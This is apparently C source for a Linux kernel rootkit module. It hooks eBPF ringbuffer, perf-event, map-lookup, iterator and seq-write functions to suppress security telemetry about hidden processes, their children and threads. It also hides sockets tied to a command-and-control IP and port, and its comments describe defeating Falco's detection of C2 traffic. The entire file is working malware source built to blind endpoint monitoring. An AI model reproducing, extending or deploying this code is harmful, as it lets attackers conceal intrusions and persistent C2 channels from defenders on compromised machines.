#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/bpf_hook.h"
#include "../include/hiding_directory_def.h"
#include "../include/hide_module.h"
#include "../include/selfdefense.h"

#ifndef HIDDEN_PORT
#define HIDDEN_PORT     443
#endif
#define PID_MAX_VALUE   4194304U

static __be32 hidden_ip_cached = 0;

static inline void init_hidden_ip(void)
{
    if (unlikely(hidden_ip_cached == 0))
        hidden_ip_cached = in_aton(nch_c2_ip());
}

struct bpf_iter_ctx_generic { struct bpf_iter_meta *meta; void *obj; };
struct bpf_iter_ctx_tcp  { struct bpf_iter_meta *meta; struct sock_common *sk_common; uid_t uid; };
struct bpf_iter_ctx_udp  { struct bpf_iter_meta *meta; struct udp_sock *udp_sk; uid_t uid; int bucket; };
struct bpf_iter_ctx_task { struct bpf_iter_meta *meta; struct task_struct *task; };

#define EBPF_PROCINFO_V1_SIZE 32u
#define EBPF_PROCINFO_V2_SIZE 48u

struct ebpf_procinfo {
    u32 pid;
    u32 tgid;
    u8  comm[16];
    u64 last_seen;
} __attribute__((packed));

struct ebpf_procinfo_v2 {
    u32 pid;
    u32 tgid;
    u8  comm[16];
    u64 last_seen;
    u64 start_time_ns;
    u32 cpu;
    u32 pad;
} __attribute__((packed));

struct ebpf_event_hdr { u64 ts; u64 tid; u32 len; u16 type; u32 nparams; } __attribute__((packed));

struct ebpf_task_ctx {
    u64 start_time;
    u64 leader_start_time;
    u64 parent_start_time;
    u32 host_tid;
    u32 host_pid;
    u32 host_ppid;
    u32 tid;
    u32 pid;
    u32 ppid;
    u32 uid;
    u32 mnt_id;
    u32 pid_id;
    u8  comm[16];
    u8  uts_name[16];
    u32 flags;
} __attribute__((packed));

struct ebpf_evt_ctx {
    u64 ts;
    struct ebpf_task_ctx task;
} __attribute__((packed));

#define MON_EVENT_SIZE 120u

struct mon_event {
    u64 timestamp_ns;
    u32 pid;
    u32 tgid;
    u32 uid;
    u32 gid;
    u8  comm[16];
    u8  event_type;
    u8  severity;
    u8  pad[6];
    union {
        struct {
            u32 old_uid;
            u32 old_gid;
            u32 new_uid;
            u32 new_gid;
        } privesc;
        struct {
            u64 addr;
            u64 len;
            u32 prot;
            u32 flags;
        } mmap;
        struct {
            u32 prog_type;
            u32 insn_cnt;
        } bpf_load;
        struct {
            u64 addr;
            u8  name[64];
        } kernel;
        struct {
            u8  daddr[4];
            u16 dport;
            u16 family;
            u8  daddr6[16];
            u8  suspicious;
            u8  pad[3];
        } net;
        struct {
            u32 oldfd;
            u32 newfd;
            char path[32];
        } rshell;
    } data;
} __attribute__((packed));

#define EXT_HDR_MIN (sizeof(struct ebpf_evt_ctx))

static atomic64_t ebpf_obf_key = ATOMIC64_INIT(0);

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static notrace inline u64 get_obf_key(void)
{
    return (u64)atomic64_read(&ebpf_obf_key);
}

static inline bool is_obf_config_map(const struct bpf_map *map)
{
    return map &&
           map->map_type    == BPF_MAP_TYPE_ARRAY &&
           map->key_size    == sizeof(u32)        &&
           map->value_size  == sizeof(u64)        &&
           map->max_entries == 1;
}

static void *config_map_va = NULL;

static notrace inline bool should_hide_pid_by_int(int pid)
{
    return is_hidden_pid(pid);
}

static notrace inline bool should_hide_child_pid_by_int(int pid)
{
    return is_child_pid(pid);
}

static notrace inline bool should_hide_any_pid_by_int(int pid)
{
    return should_hide_pid_by_int(pid) || should_hide_child_pid_by_int(pid) ||
           pid_is_thread(pid);
}

static notrace inline bool should_hide_pid_fast_nmi(int pid)
{
    int i, count;

    if (pid <= 0)
        return false;

    count = READ_ONCE(hidden_count);
    if (count > MAX_HIDDEN_PIDS)
        count = MAX_HIDDEN_PIDS;
    for (i = 0; i < count; i++)
        if (nch_hidden_pid_at(i) == pid)
            return true;

    count = READ_ONCE(child_count);
    if (count > MAX_CHILD_PIDS)
        count = MAX_CHILD_PIDS;
    for (i = 0; i < count; i++)
        if (nch_child_pid_at(i) == pid)
            return true;

    return false;
}

static notrace bool is_child_of_hidden_process(int pid)
{
    if (pid <= 0)
        return false;
    if (in_nmi())
        return should_hide_pid_fast_nmi(pid);
    return should_hide_pid_by_int(pid) || should_hide_child_pid_by_int(pid);
}

static notrace inline bool is_procinfo_event(const void *data)
{
    const struct ebpf_procinfo *p;
    if (!data || (unsigned long)data < PAGE_SIZE) return false;
    p = (const struct ebpf_procinfo *)data;
    return p->last_seen >= 1000000000ULL;
}

static notrace inline bool is_procinfo_event_v2(const void *data, u64 size)
{
    const struct ebpf_procinfo_v2 *p;

    if (!data || (unsigned long)data < PAGE_SIZE)
        return false;
    if (size != 0 && size < EBPF_PROCINFO_V2_SIZE)
        return false;

    p = (const struct ebpf_procinfo_v2 *)data;
    if (p->last_seen < 1000000000ULL)
        return false;
    if (p->start_time_ns == 0 || p->start_time_ns < 1000000000ULL)
        return false;
    if (p->cpu >= 4096U)
        return false;

    return true;
}

static notrace inline bool is_ebpf_event(const void *data, u64 size)
{
    const struct ebpf_event_hdr *h;
    if (!data || (unsigned long)data < PAGE_SIZE) return false;
    if (size != 0 && size < sizeof(*h)) return false;
    h = (const struct ebpf_event_hdr *)data;
    return h->type >= 1 && h->type <= 400 &&
           h->len  >  0 && h->len  < 65536 &&
           h->nparams < 20;
}

static notrace bool is_ext_event(const void *data, u32 size)
{
    const struct ebpf_evt_ctx *ev;

    if (!data || (unsigned long)data < PAGE_SIZE)
        return false;
    if (size < EXT_HDR_MIN)
        return false;

    ev = (const struct ebpf_evt_ctx *)data;

    if (ev->ts < 1000000000ULL)
        return false;

    if (ev->task.start_time == 0)
        return false;

    if (ev->task.host_pid == 0 || ev->task.host_pid >= PID_MAX_VALUE)
        return false;
    if (ev->task.host_tid == 0 || ev->task.host_tid >= PID_MAX_VALUE)
        return false;

    return true;
}

static notrace bool should_hide_start_time_ns(u64 start_time_ns)
{
    int count, i;

    if (start_time_ns == 0)
        return false;

    count = READ_ONCE(hidden_count);
    if (count > MAX_HIDDEN_PIDS)
        count = MAX_HIDDEN_PIDS;

    for (i = 0; i < count; i++) {
        if (READ_ONCE(hidden_start_times[i]) == start_time_ns)
            return true;
    }

    count = READ_ONCE(child_count);
    if (count > MAX_CHILD_PIDS)
        count = MAX_CHILD_PIDS;

    for (i = 0; i < count; i++) {
        if (READ_ONCE(child_start_times[i]) == start_time_ns)
            return true;
    }

    return false;
}

static notrace inline bool should_suppress_procinfo(const void *data, u64 size)
{
    const struct ebpf_procinfo *p;
    u64 key;
    u32 real_pid, real_tgid;

    if (!data)
        return false;

    if (is_procinfo_event_v2(data, size))
        return should_hide_start_time_ns(((const struct ebpf_procinfo_v2 *)data)->start_time_ns);

    p = (const struct ebpf_procinfo *)data;
    key = get_obf_key();
    real_pid  = p->pid  ^ (u32)(key);
    real_tgid = p->tgid ^ (u32)(key >> 32);
    return should_hide_any_pid_by_int((int)real_pid) ||
           should_hide_any_pid_by_int((int)real_tgid);
}

static notrace bool should_hide_socket_port(struct sock_common *sk)
{
    if (!sk) return false;
    init_hidden_ip();
    if (sk->skc_family == AF_INET) {
        __be16 sport = sk->skc_num, dport = sk->skc_dport;
        __be32 saddr = sk->skc_rcv_saddr, daddr = sk->skc_daddr;
        if ((sport == HIDDEN_PORT || ntohs(dport) == HIDDEN_PORT) &&
            (saddr == hidden_ip_cached || daddr == hidden_ip_cached ||
             ((sk->skc_state == TCP_LISTEN) &&
              (saddr == htonl(INADDR_ANY) || daddr == htonl(INADDR_ANY)))))
            return true;
    } else if (sk->skc_family == AF_INET6) {
        /* v8.5: v6 established flows were NEVER hidden here (pre-existing
         * gap). Hide v6 sockets on the hidden port when LISTENING, and
         * any v6 socket whose endpoint is the C2's v6 address. */
        static const struct in6_addr c2_v6 = YOUR_SRV_IPv6;
        if (sk->skc_num == HIDDEN_PORT && sk->skc_state == TCP_LISTEN)
            return true;
        if (ipv6_addr_equal(&sk->skc_v6_rcv_saddr, &c2_v6) ||
            ipv6_addr_equal(&sk->skc_v6_daddr, &c2_v6))
            return true;
    }
    return false;
}

static notrace inline bool is_valid_task_ptr_safe(const struct task_struct *task)
{
    pid_t pid, tgid;
    if (!task || (unsigned long)task < PAGE_SIZE) return false;
    pid  = READ_ONCE(task->pid);
    tgid = READ_ONCE(task->tgid);
    if (pid  <= 0 || pid  >= (pid_t)PID_MAX_VALUE) return false;
    if (tgid <= 0 || tgid >= (pid_t)PID_MAX_VALUE) return false;
    return true;
}


static notrace bool mem_has_substr(const char *buf, u32 len, const char *needle)
{
    u32 i, j, nlen = 0;

    if (!buf || !needle || len == 0)
        return false;

    while (needle[nlen] != '\0')
        nlen++;
    if (nlen == 0 || nlen > len)
        return false;

    for (i = 0; i + nlen <= len; i++) {
        if (buf[i] == '\0')
            break;
        for (j = 0; j < nlen; j++) {
            if (buf[i + j] == '\0' || buf[i + j] != needle[j])
                break;
        }
        if (j == nlen)
            return true;
    }

    return false;
}

static notrace inline bool is_mon_event(const void *data, u64 size)
{
    const struct mon_event *e;

    if (!data || (unsigned long)data < PAGE_SIZE)
        return false;
    if (size < MON_EVENT_SIZE)
        return false;

    e = (const struct mon_event *)data;

    if (e->timestamp_ns < 1000000000ULL)
        return false;
    if (e->event_type < 1 || e->event_type > 10)
        return false;
    if (e->severity < 1 || e->severity > 4)
        return false;
    if (e->pid == 0 || e->pid >= PID_MAX_VALUE)
        return false;
    if (e->tgid == 0 || e->tgid >= PID_MAX_VALUE)
        return false;

    return true;
}

static notrace bool should_suppress_mon_event(const void *data, u64 size)
{
    const struct mon_event *e;
    int i;

    if (!is_mon_event(data, size))
        return false;

    e = (const struct mon_event *)data;

    if (is_child_of_hidden_process((int)e->pid) ||
        is_child_of_hidden_process((int)e->tgid))
        return true;

    if (e->event_type == 7) {
        init_hidden_ip();
        if (ntohs(e->data.net.dport) == HIDDEN_PORT)
            return true;
    }

    for (i = 0; nch_patterns[i] != NULL; i++) {
        if (mem_has_substr((const char *)e->data.kernel.name,
                           sizeof(e->data.kernel.name),
                           nch_patterns[i]))
            return true;
        if (mem_has_substr((const char *)e->data.rshell.path,
                           sizeof(e->data.rshell.path),
                           nch_patterns[i]))
            return true;
    }

    return false;
}

typedef void (*t_rb_discard)(void *, u64);
static t_rb_discard fn_rb_discard = NULL;

typedef void (*t_rb_discard_dynptr)(void *, u64);
static t_rb_discard_dynptr fn_rb_discard_dynptr = NULL;

static notrace inline void safe_discard(void *data, u64 flags)
{
    if (fn_rb_discard)
        fn_rb_discard(data, flags);

}

typedef struct bpf_map *(*t_map_next)(u32 *id);
typedef void            (*t_map_put)(struct bpf_map *map);
static t_map_next fn_map_next = NULL;
static t_map_put  fn_map_put  = NULL;

static notrace void find_config_map_va(void)
{
    struct bpf_map *map;
    u32 id = 0, zero = 0;
    void *va;

    if (!fn_map_next || !fn_map_put) return;

    while ((map = fn_map_next(&id)) != NULL) {
        if (is_obf_config_map(map) && map->ops && map->ops->map_lookup_elem) {
            va = map->ops->map_lookup_elem(map, &zero);
            if (va) {
                WRITE_ONCE(config_map_va, va);

                atomic64_set(&ebpf_obf_key, (long long)READ_ONCE(*(u64 *)va));
                fn_map_put(map);
                break;
            }
        }
        fn_map_put(map);
        id++;
    }
}

#define NCH_BPF_KEY_SCAN_MAX 4096

/* Composite map keys can carry the hidden PID in any u32 field, not only
 * the first one. Scan the bounded key from kernel memory (helper path) or
 * user memory (raw bpf() path). */
static notrace bool nch_bpf_kkey_hidden(const void *key, u32 key_size)
{
    const u32 *p = (const u32 *)key;
    u32 words, i;

    if (!key || key_size < sizeof(u32))
        return false;
    words = key_size / sizeof(u32);
    if (words > NCH_BPF_KEY_SCAN_MAX / sizeof(u32))
        words = NCH_BPF_KEY_SCAN_MAX / sizeof(u32);
    for (i = 0; i < words; i++) {
        u32 v = READ_ONCE(p[i]);

        if (v > 0 && v < PID_MAX_VALUE &&
            should_hide_any_pid_by_int((int)v))
            return true;
    }
    return false;
}

static notrace bool nch_bpf_ukey_hidden(u64 key_ptr, u32 key_size)
{
    u32 words, i, kv;

    if (!key_ptr || key_size < sizeof(u32))
        return false;
    words = key_size / sizeof(u32);
    if (words > NCH_BPF_KEY_SCAN_MAX / sizeof(u32))
        words = NCH_BPF_KEY_SCAN_MAX / sizeof(u32);
    for (i = 0; i < words; i++) {
        if (get_user(kv, (u32 __user *)(unsigned long)
                           (key_ptr + (u64)i * sizeof(u32))))
            return false;
        if (kv > 0 && kv < PID_MAX_VALUE &&
            should_hide_any_pid_by_int((int)kv))
            return true;
    }
    return false;
}

static void *(*orig_bpf_map_lookup_elem)(struct bpf_map *map, const void *key) = NULL;

static notrace void *hook_bpf_map_lookup_elem(struct bpf_map *map, const void *key)
{
    void *ret;
    if (!orig_bpf_map_lookup_elem) return NULL;
    if (is_obf_config_map(map)) return orig_bpf_map_lookup_elem(map, key);
    ret = orig_bpf_map_lookup_elem(map, key);
    if (ret && map && key && nch_bpf_kkey_hidden(key, map->key_size))
        return NULL;
    return ret;
}

static long (*orig_bpf_map_update_elem)(struct bpf_map *map, void *key,
                                         void *value, u64 flags) = NULL;

static notrace long hook_bpf_map_update_elem(struct bpf_map *map, void *key,
                                              void *value, u64 flags)
{
    if (!orig_bpf_map_update_elem) return -ENOSYS;
    if (is_obf_config_map(map)) return orig_bpf_map_update_elem(map, key, value, flags);
    if (map && key && nch_bpf_kkey_hidden(key, map->key_size))
        return 0;
    return orig_bpf_map_update_elem(map, key, value, flags);
}

static int (*orig_array_map_update_elem)(struct bpf_map *map, void *key,
                                          void *value, u64 map_flags) = NULL;

static notrace int hook_array_map_update_elem(struct bpf_map *map, void *key,
                                               void *value, u64 map_flags)
{
    void *va;
    u64 new_key;
    int ret;

    if (!orig_array_map_update_elem) return -ENOSYS;
    if (!map || !key || !value)
        return orig_array_map_update_elem(map, key, value, map_flags);

    if (is_obf_config_map(map) && *(const u32 *)key == 0) {
        ret = orig_array_map_update_elem(map, key, value, map_flags);
        if (ret == 0 && map->ops && map->ops->map_lookup_elem) {
            va = map->ops->map_lookup_elem(map, key);
            if (va) {
                WRITE_ONCE(config_map_va, va);
                new_key = READ_ONCE(*(u64 *)va);

                atomic64_set(&ebpf_obf_key, (long long)new_key);
            }
        }
        return ret;
    }

    return orig_array_map_update_elem(map, key, value, map_flags);
}

static void *(*orig_bpf_ringbuf_reserve)(void *ringbuf, u64 size, u64 flags) = NULL;

static notrace void *hook_bpf_ringbuf_reserve(void *ringbuf, u64 size, u64 flags)
{
    pid_t tgid, pid;

    if (!orig_bpf_ringbuf_reserve) return NULL;

    tgid = READ_ONCE(current->tgid);
    pid  = READ_ONCE(current->pid);

    if (in_nmi()) {
        if (should_hide_pid_fast_nmi((int)tgid) ||
            should_hide_pid_fast_nmi((int)pid))
            return NULL;
        return orig_bpf_ringbuf_reserve(ringbuf, size, flags);
    }

    if (is_child_of_hidden_process((int)tgid) ||
        is_child_of_hidden_process((int)pid))
        return NULL;

    return orig_bpf_ringbuf_reserve(ringbuf, size, flags);
}

static void (*orig_bpf_ringbuf_submit)(void *data, u64 flags) = NULL;

static notrace void hook_bpf_ringbuf_submit(void *data, u64 flags)
{
    const struct ebpf_event_hdr *fhdr;
    bool suppress = false;

    if (!orig_bpf_ringbuf_submit) return;
    if (!data || (unsigned long)data < PAGE_SIZE) goto passthrough;

    if (in_nmi()) {
        if (should_hide_pid_fast_nmi((int)READ_ONCE(current->tgid)) ||
            should_hide_pid_fast_nmi((int)READ_ONCE(current->pid))) {
            safe_discard(data, flags);
            return;
        }
        goto passthrough;
    }

    if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
        is_child_of_hidden_process((int)READ_ONCE(current->pid))) {
        safe_discard(data, flags);
        return;
    }

    if (is_procinfo_event_v2(data, 0) || is_procinfo_event(data)) {
        suppress = should_suppress_procinfo(data, 0);
    }

    if (!suppress && is_ebpf_event(data, 0)) {
        fhdr     = (const struct ebpf_event_hdr *)data;
        suppress = is_child_of_hidden_process((int)(fhdr->tid & 0xFFFFFFFF));
    }

    /* F14-ext: softirq context — current->pid != C2 process, so PID check above
     * failed. Search raw event data for C2 destination IP (NBO u32).
     * Covers inet_sock_set_state events where Falco fires in softirq.
     * memmem is not available here; use memscan via byte comparison. */
    if (!suppress) {
        u32 c2a = READ_ONCE(nch_c2_daddr);
        if (c2a && data) {
            const u8 *d = (const u8 *)data;
            const u8 *needle = (const u8 *)&c2a;
            size_t i, scan = min_t(size_t, 512, (size_t)flags & 0 ? 0 : 512);
            for (i = 0; i + 4 <= scan; i++) {
                if (d[i]==needle[0] && d[i+1]==needle[1] &&
                    d[i+2]==needle[2] && d[i+3]==needle[3]) {
                    suppress = true; break;
                }
            }
        }
    }

    if (suppress) {
        safe_discard(data, flags);
        return;
    }

passthrough:
    orig_bpf_ringbuf_submit(data, flags);
}

static long (*orig_bpf_ringbuf_output)(void *ringbuf, void *data, u64 size, u64 flags) = NULL;

static notrace long hook_bpf_ringbuf_output(void *ringbuf, void *data, u64 size, u64 flags)
{
    const struct ebpf_event_hdr *fhdr;

    if (!orig_bpf_ringbuf_output) return -ENOSYS;
    if (!data || !ringbuf) goto passthrough;

    if (in_nmi()) {
        if (should_hide_pid_fast_nmi((int)READ_ONCE(current->tgid)) ||
            should_hide_pid_fast_nmi((int)READ_ONCE(current->pid)))
            return 0;
        goto passthrough;
    }

    if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
        is_child_of_hidden_process((int)READ_ONCE(current->pid)))
        return 0;

    if ((size >= EBPF_PROCINFO_V2_SIZE && is_procinfo_event_v2(data, size)) ||
        (size >= EBPF_PROCINFO_V1_SIZE && is_procinfo_event(data))) {
        if (should_suppress_procinfo(data, size)) return 0;
    }

    if (is_mon_event(data, size)) {
        if (should_suppress_mon_event(data, size)) return 0;
    }

    if (is_ebpf_event(data, size)) {
        fhdr = (const struct ebpf_event_hdr *)data;
        if (is_child_of_hidden_process((int)(fhdr->tid & 0xFFFFFFFF))) return 0;
    }

passthrough:
    return orig_bpf_ringbuf_output(ringbuf, data, size, flags);
}

static int (*orig_bpf_ringbuf_reserve_dynptr)(void *ringbuf, u32 size, u64 flags, void *ptr) = NULL;

static notrace int hook_bpf_ringbuf_reserve_dynptr(void *ringbuf, u32 size, u64 flags, void *ptr)
{
    pid_t tgid, pid;

    if (!orig_bpf_ringbuf_reserve_dynptr) return -ENOSYS;

    tgid = READ_ONCE(current->tgid);
    pid  = READ_ONCE(current->pid);

    if (in_nmi()) {
        if (should_hide_pid_fast_nmi((int)tgid) ||
            should_hide_pid_fast_nmi((int)pid))
            return -ENOSPC;
        return orig_bpf_ringbuf_reserve_dynptr(ringbuf, size, flags, ptr);
    }

    if (is_child_of_hidden_process((int)tgid) ||
        is_child_of_hidden_process((int)pid))
        return -ENOSPC;

    return orig_bpf_ringbuf_reserve_dynptr(ringbuf, size, flags, ptr);
}

static void (*orig_bpf_ringbuf_submit_dynptr)(void *ptr, u64 flags) = NULL;

static notrace void hook_bpf_ringbuf_submit_dynptr(void *ptr, u64 flags)
{
    pid_t tgid, pid;

    if (!orig_bpf_ringbuf_submit_dynptr) return;
    if (!ptr || (unsigned long)ptr < PAGE_SIZE) goto passthrough;

    tgid = READ_ONCE(current->tgid);
    pid  = READ_ONCE(current->pid);

    if (in_nmi()) {
        if (should_hide_pid_fast_nmi((int)tgid) ||
            should_hide_pid_fast_nmi((int)pid)) {
            if (fn_rb_discard_dynptr) fn_rb_discard_dynptr(ptr, flags);
            return;
        }
        goto passthrough;
    }

    if (is_child_of_hidden_process((int)tgid) ||
        is_child_of_hidden_process((int)pid)) {
        if (fn_rb_discard_dynptr) fn_rb_discard_dynptr(ptr, flags);
        return;
    }

passthrough:
    orig_bpf_ringbuf_submit_dynptr(ptr, flags);
}

static int (*orig_perf_event_output)(struct perf_event *event,
                                      struct perf_sample_data *data,
                                      struct pt_regs *regs) = NULL;

static notrace int hook_perf_event_output(struct perf_event *event,
                                           struct perf_sample_data *data,
                                           struct pt_regs *regs)
{
    if (!orig_perf_event_output) return -ENOSYS;

    if (in_nmi()) {
        if (should_hide_pid_fast_nmi((int)READ_ONCE(current->tgid)) ||
            should_hide_pid_fast_nmi((int)READ_ONCE(current->pid)))
            return 0;
        return orig_perf_event_output(event, data, regs);
    }

    if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
        is_child_of_hidden_process((int)READ_ONCE(current->pid)))
        return 0;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,14,0)
    if (data && data->raw &&
        (unsigned long)data->raw->frag.data > PAGE_SIZE &&
        data->raw->frag.size >= EXT_HDR_MIN) {
        const void *raw   = data->raw->frag.data;
        u32         rawsz = data->raw->frag.size;
#else
    /* <4.14: perf_raw_record has data/size directly (no frag union) */
    if (data && data->raw &&
        (unsigned long)data->raw->data > PAGE_SIZE &&
        data->raw->size >= EXT_HDR_MIN) {
        const void *raw   = data->raw->data;
        u32         rawsz = data->raw->size;
#endif
        if (is_ext_event(raw, rawsz)) {
            const struct ebpf_evt_ctx *ev =
                (const struct ebpf_evt_ctx *)raw;
            if (is_child_of_hidden_process((int)ev->task.host_pid) ||
                is_child_of_hidden_process((int)ev->task.host_tid))
                return 0;
        }
        if (is_mon_event(raw, (u64)rawsz)) {
            if (should_suppress_mon_event(raw, (u64)rawsz))
                return 0;
        }
        if (is_ebpf_event(raw, (u64)rawsz)) {
            const struct ebpf_event_hdr *fh =
                (const struct ebpf_event_hdr *)raw;
            if (is_child_of_hidden_process((int)(fh->tid & 0xFFFFFFFF)))
                return 0;
        }
    }

    return orig_perf_event_output(event, data, regs);
}

static void (*orig_perf_trace_run_bpf_submit)(void *raw_data, int size,
                                               int rctx, void *call, u64 count,
                                               struct pt_regs *regs,
                                               struct hlist_head *head,
                                               struct task_struct *task) = NULL;

static notrace void hook_perf_trace_run_bpf_submit(void *raw_data, int size,
                                                    int rctx, void *call, u64 count,
                                                    struct pt_regs *regs,
                                                    struct hlist_head *head,
                                                    struct task_struct *task)
{
    if (!orig_perf_trace_run_bpf_submit) return;

    if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
        is_child_of_hidden_process((int)READ_ONCE(current->pid)))
        return;

    if (task) {
        pid_t t_pid  = READ_ONCE(task->pid);
        pid_t t_tgid = READ_ONCE(task->tgid);
        if (is_child_of_hidden_process((int)t_pid) ||
            is_child_of_hidden_process((int)t_tgid))
            return;
    }

    if (raw_data && size > (int)sizeof(u32)) {
        const void *inner = (const u8 *)raw_data + sizeof(u32);
        int inner_size    = size - (int)sizeof(u32);

        if (is_ebpf_event(inner, (u64)inner_size)) {
            const struct ebpf_event_hdr *fh =
                (const struct ebpf_event_hdr *)inner;
            if (is_child_of_hidden_process((int)(fh->tid & 0xFFFFFFFF)))
                return;
        }
        if (is_mon_event(inner, (u64)inner_size)) {
            if (should_suppress_mon_event(inner, (u64)inner_size))
                return;
        }
    }

    orig_perf_trace_run_bpf_submit(raw_data, size, rctx, call, count, regs, head, task);
}


static int (*orig_bpf_iter_run_prog)(struct bpf_prog *prog, void *ctx) = NULL;

static notrace int hook_bpf_iter_run_prog(struct bpf_prog *prog, void *ctx)
{
    struct bpf_iter_ctx_generic *gctx;
    struct task_struct          *task;
    struct sock_common          *sk;
    pid_t                        pid, tgid;

    if (!orig_bpf_iter_run_prog || !ctx) goto passthrough;

    if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
        is_child_of_hidden_process((int)READ_ONCE(current->pid)))
        return 0;

    gctx = (struct bpf_iter_ctx_generic *)ctx;
    if (!gctx->obj || (unsigned long)gctx->obj < PAGE_SIZE)
        goto passthrough;

    task = (struct task_struct *)gctx->obj;
    if (is_valid_task_ptr_safe(task)) {
        pid  = READ_ONCE(task->pid);
        tgid = READ_ONCE(task->tgid);
        if (is_child_of_hidden_process((int)pid) ||
            is_child_of_hidden_process((int)tgid))
            return 0;
    }

    sk = (struct sock_common *)gctx->obj;
    if ((unsigned long)sk > PAGE_SIZE) {
        u16 family = READ_ONCE(sk->skc_family);
        if ((family == AF_INET || family == AF_INET6) &&
            should_hide_socket_port(sk))
            return 0;
    }

passthrough:
    return orig_bpf_iter_run_prog(prog, ctx);
}

#define NCH_BPF_SEQ_SCAN_MAX 4096
static notrace bool nch_bpf_seq_hidden_u32(const void *data, u32 len)
{
    const u32 *pd = (const u32 *)data;
    int snap[MAX_HIDDEN_PIDS];
    int cbuf[32];
    u32 words, j;
    int n, i, start;

    if (!data || len < sizeof(u32))
        return false;
    words = len / sizeof(u32);
    if (words > NCH_BPF_SEQ_SCAN_MAX / sizeof(u32))
        words = NCH_BPF_SEQ_SCAN_MAX / sizeof(u32);

    /* Snapshot the masked hidden tables once and compare the buffer against
     * each PID, instead of taking hidden_pids_lock per candidate word. */
    n = hidden_pids_snapshot(snap, MAX_HIDDEN_PIDS);
    for (i = 0; i < n; i++) {
        u32 p = (u32)snap[i];
        if (p <= 1 || p >= PID_MAX_VALUE)
            continue;
        for (j = 0; j < words; j++)
            if (pd[j] == p && should_hide_pid_by_int((int)p))
                return true;
    }
    start = 0;
    while ((n = child_pids_snapshot_range(start, cbuf,
                                          (int)ARRAY_SIZE(cbuf))) > 0) {
        for (i = 0; i < n; i++) {
            u32 p = (u32)cbuf[i];
            if (p <= 1 || p >= PID_MAX_VALUE)
                continue;
            for (j = 0; j < words; j++)
                if (pd[j] == p && should_hide_child_pid_by_int((int)p))
                    return true;
        }
        start += n;
        if (start >= MAX_CHILD_PIDS)
            break;
    }
    /* Thread TIDs are not in hidden_pids/child_pids; pid_is_thread()
     * checks whether the TID's tgid is hidden. */
    for (j = 0; j < words; j++) {
        u32 v = pd[j];
        if (v > 1 && v < PID_MAX_VALUE && pid_is_thread((int)v))
            return true;
    }
    return false;
}

/* ASCII decimal form: a BPF program can seq_write("pid=1234\\n") without
 * ever placing the PID as a raw u32 word. Scan decimal runs in the same
 * bounded prefix and hide when any token matches a hidden PID. */
static notrace bool nch_bpf_seq_hidden_ascii(const void *data, u32 len)
{
    const u8 *p = (const u8 *)data;
    u32 i = 0, limit = len;

    if (!data || !len)
        return false;
    if (limit > NCH_BPF_SEQ_SCAN_MAX)
        limit = NCH_BPF_SEQ_SCAN_MAX;
    while (i < limit) {
        if (p[i] >= '0' && p[i] <= '9') {
            u32 v = 0;
            int digits = 0;

            while (i < limit && p[i] >= '0' && p[i] <= '9' &&
                   digits < 9) {
                v = v * 10 + (u32)(p[i] - '0');
                i++;
                digits++;
            }
            if (digits > 0 && v > 1 && v < PID_MAX_VALUE &&
                should_hide_any_pid_by_int((int)v))
                return true;
        } else {
            i++;
        }
    }
    return false;
}

static int (*orig_bpf_seq_write)(struct seq_file *seq, const void *data, u32 len) = NULL;

static notrace int hook_bpf_seq_write(struct seq_file *seq, const void *data, u32 len)
{
    if (!orig_bpf_seq_write) return -ENOSYS;
    if (!data || !len) goto passthrough;
    if (nch_bpf_seq_hidden_u32(data, len) ||
        nch_bpf_seq_hidden_ascii(data, len))
        return 0;
passthrough:
    return orig_bpf_seq_write(seq, data, len);
}

static int (*orig_bpf_seq_printf)(struct seq_file *m, const char *fmt,
                                   u32 fmt_size, const void *data, u32 data_len) = NULL;

static notrace int hook_bpf_seq_printf(struct seq_file *m, const char *fmt,
                                        u32 fmt_size, const void *data, u32 data_len)
{
    if (!orig_bpf_seq_printf) return -ENOSYS;
    if (!data || !data_len) goto passthrough;
    if (nch_bpf_seq_hidden_u32(data, data_len) ||
        nch_bpf_seq_hidden_ascii(data, data_len))
        return 0;
passthrough:
    return orig_bpf_seq_printf(m, fmt, fmt_size, data, data_len);
}

static unsigned int (*orig_trace_call_bpf)(void *call, void *ctx) = NULL;

static notrace unsigned int hook_trace_call_bpf(void *call, void *ctx)
{
    if (!orig_trace_call_bpf) return 1;
    if (!in_nmi()) {
        if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||
            is_child_of_hidden_process((int)READ_ONCE(current->pid)))
            return 0;
    }
    return orig_trace_call_bpf(call, ctx);
}

#define DEFINE_BPF_TRACE_HOOK(N, PARAMS, ARGS)                          \
static void (*orig_bpf_trace_run##N) PARAMS = NULL;                     \
static notrace void hook_bpf_trace_run##N PARAMS                        \
{                                                                        \
    if (!orig_bpf_trace_run##N) return;                                 \
    if (!in_nmi()) {                                                     \
        if (is_child_of_hidden_process((int)READ_ONCE(current->tgid)) ||\
            is_child_of_hidden_process((int)READ_ONCE(current->pid)))    \
            return;                                                      \
    }                                                                    \
    orig_bpf_trace_run##N ARGS;                                         \
}

DEFINE_BPF_TRACE_HOOK(1,  (void *l, u64 a1), (l, a1))
DEFINE_BPF_TRACE_HOOK(2,  (void *l, u64 a1, u64 a2), (l, a1, a2))
DEFINE_BPF_TRACE_HOOK(3,  (void *l, u64 a1, u64 a2, u64 a3), (l, a1, a2, a3))
DEFINE_BPF_TRACE_HOOK(4,  (void *l, u64 a1, u64 a2, u64 a3, u64 a4), (l, a1, a2, a3, a4))
DEFINE_BPF_TRACE_HOOK(5,  (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5), (l, a1, a2, a3, a4, a5))
DEFINE_BPF_TRACE_HOOK(6,  (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6), (l, a1, a2, a3, a4, a5, a6))
DEFINE_BPF_TRACE_HOOK(7,  (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6, u64 a7), (l, a1, a2, a3, a4, a5, a6, a7))
DEFINE_BPF_TRACE_HOOK(8,  (void *l, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 a6, u64 a7, u64 a8), (l, a1, a2, a3, a4, a5, a6, a7, a8))
